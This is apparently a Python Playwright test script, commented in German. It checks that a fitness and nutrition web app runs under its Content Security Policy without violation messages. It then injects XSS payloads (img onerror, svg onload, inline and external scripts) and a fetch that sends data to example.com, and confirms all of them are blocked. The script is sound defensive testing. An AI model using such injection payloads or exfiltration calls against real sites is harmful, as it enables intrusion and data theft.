# Läuft die Website mit der Schutzregel ohne Meldungen? Und blockt sie eingeschleusten Code?
from pfad import sync_playwright
import json
ok=lambda n,x,i='':print(('ok   ' if x else 'FEHLER ')+n,str(i)[:400]); D=json.load(open('demo.json'))
with sync_playwright() as p:
    b=p.chromium.launch(args=["--use-angle=swiftshader","--enable-unsafe-swiftshader","--proxy-server=direct://","--use-fake-device-for-media-stream","--use-fake-ui-for-media-stream"])
    ctx=b.new_context(viewport={"width":390,"height":844},service_workers='allow'); ctx.route("**/www.gstatic.com/**", lambda r: r.abort()); ctx.add_init_script(path="fbmock.js"); pg=ctx.new_page(); E=[]; V=[]
    pg.on('pageerror',lambda e:E.append(str(e)[:200])); pg.on('console',lambda m: V.append(m.text[:260]) if 'Content Security' in m.text or 'violates' in m.text else None)
    st={'test_users/u1/docs/cfg':D['cfg']}; st.update({'test_users/u1/docs/m-'+k:{'u':v['u'],'e':v['e'],'del':v['del']} for k,v in D['m'].items()}); st['test_users/u1/docs/hk']=D.get('hk')
    pg.goto("http://localhost:8765/test/"); pg.evaluate("s=>{localStorage.clear();localStorage.setItem('ht-onb','1');localStorage.setItem('heimtraining-seen','999');localStorage.setItem('__fbuser',JSON.stringify({uid:'u1',email:'a@b.de'}));localStorage.setItem('__fbadmin','1');localStorage.setItem('__fbstore',JSON.stringify(s))}",st); pg.reload(); pg.wait_for_timeout(3500)
    k=lambda s: pg.evaluate("s=>{const e=document.querySelector(s);if(!e)return 'fehlt '+s;e.click()}",s)
    for t in ('today','plan','food','coach','stats'): k(f'#nav [data-t={t}]'); pg.wait_for_timeout(700)
    pg.evaluate("document.querySelector('#nav [data-t=food]').click()"); pg.wait_for_timeout(400); k('[data-a=fAdd]'); pg.wait_for_timeout(500); k('[data-a=scanOpen]'); pg.wait_for_timeout(2500); print('Scanner:',pg.evaluate("(document.querySelector('#scan-st')||{}).innerText"), pg.evaluate("!!window.ZXing")); k('[data-a=close]'); pg.wait_for_timeout(500)
    # Foto-Erkennung (WebAssembly im Arbeiter)
    k('[data-a=fAdd]'); pg.wait_for_timeout(400); k('[data-a=photoOpen]'); pg.wait_for_timeout(500)
    print('Foto-Blatt:',pg.evaluate("document.querySelector('#sheet').innerText.slice(0,120)"))
    r=pg.evaluate("()=>{const d=document.createElement('div');d.innerHTML='<img src=q onerror=\"window.__x=1\"><svg onload=\"window.__x=2\"></svg>';document.body.appendChild(d);const s=document.createElement('script');s.textContent='window.__x=3';document.body.appendChild(s);const t=document.createElement('script');t.src='https://example.com/x.js';t.onload=()=>window.__x=4;document.body.appendChild(t);return fetch('https://example.com/?daten=1').then(()=>'gesendet',e=>'blockiert')}"); pg.wait_for_timeout(800)
    ok('eingeschleuster Code läuft nicht',pg.evaluate("window.__x")is None,pg.evaluate("window.__x")); ok('Daten können nicht weg',r=='blockiert',r); print('Fehler',E); n=[v for v in V if 'example.com' not in v]; print('Meldungen vor/außer dem Angriff:',len(n)); [print('  ',v) for v in n[:8]]; b.close()
